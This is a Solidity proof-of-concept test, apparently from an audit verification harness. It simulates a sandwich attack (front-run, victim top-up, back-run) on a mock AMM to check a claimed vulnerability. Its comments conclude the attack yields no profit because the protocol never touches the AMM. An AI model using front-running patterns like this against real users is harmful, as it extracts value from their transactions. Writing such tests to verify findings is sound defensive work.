// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SimpleAMM_9116_L09b1b2b3_r4 {
    MockERC20 public tokenA;
    MockERC20 public tokenB;
    uint256 public reserveA;
    uint256 public reserveB;

    constructor(MockERC20 _a, MockERC20 _b) {
        tokenA = _a;
        tokenB = _b;
    }

    function addLiquidity(uint256 amountA, uint256 amountB) external {
        tokenA.transferFrom(msg.sender, address(this), amountA);
        tokenB.transferFrom(msg.sender, address(this), amountB);
        reserveA += amountA;
        reserveB += amountB;
    }

    function swap(address tokenIn, uint256 amountIn) external returns (uint256 amountOut) {
        bool aIn = tokenIn == address(tokenA);
        MockERC20 tIn = aIn ? tokenA : tokenB;
        MockERC20 tOut = aIn ? tokenB : tokenA;
        uint256 rIn = aIn ? reserveA : reserveB;
        uint256 rOut = aIn ? reserveB : reserveA;
        tIn.transferFrom(msg.sender, address(this), amountIn);
        uint256 amountInWithFee = amountIn * 997;
        amountOut = (amountInWithFee * rOut) / (rIn * 1000 + amountInWithFee);
        tOut.transfer(msg.sender, amountOut);
        if (aIn) {
            reserveA += amountIn;
            reserveB -= amountOut;
        } else {
            reserveB += amountIn;
            reserveA -= amountOut;
        }
    }
}

contract Exploit_9116_L09b1b2b3_r4 is ExhibitHarness {
    MockERC20 quote;
    SimpleAMM_9116_L09b1b2b3_r4 amm;
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);

    function _setupPool() private {
        quote = new MockERC20();
        amm = new SimpleAMM_9116_L09b1b2b3_r4(mockToken, quote);
        mockToken.mint(address(this), 10000e18);
        quote.mint(address(this), 10000e18);
        mockToken.approve(address(amm), type(uint256).max);
        quote.approve(address(amm), type(uint256).max);
        amm.addLiquidity(10000e18, 10000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);
        _impact("specific_timing", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(quote));

        _setupPool();

        // Owner whitelists the payment token (normal admin setup)
        blueprint.addPaymentAddress(address(mockToken));

        // Victim funds and approves the protocol for normal top-up use
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker funds and approves both tokens for the AMM round-trip
        quote.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        quote.approve(address(amm), type(uint256).max);
        mockToken.approve(address(amm), type(uint256).max);
        vm.stopPrank();

        // Attacker front-runs: buys mockToken on the AMM, pushing price up
        uint256 attackerQuoteBefore = quote.balanceOf(attacker);
        vm.prank(attacker);
        uint256 bought = amm.swap(address(quote), 500e18);

        // Victim's userTopUp executes: fixed-amount transfer, no AMM interaction
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker back-runs: sells mockToken back into the pool
        vm.prank(attacker);
        amm.swap(address(mockToken), bought);
        uint256 attackerQuoteAfter = quote.balanceOf(attacker);

        // Claimed harm: attacker profits from sandwiching the victim's topUp.
        // The protocol never touches the AMM, so the round-trip only loses fees.
        assertGt(attackerQuoteAfter, attackerQuoteBefore, "no sandwich profit: protocol does not interact with AMM");
    }
}

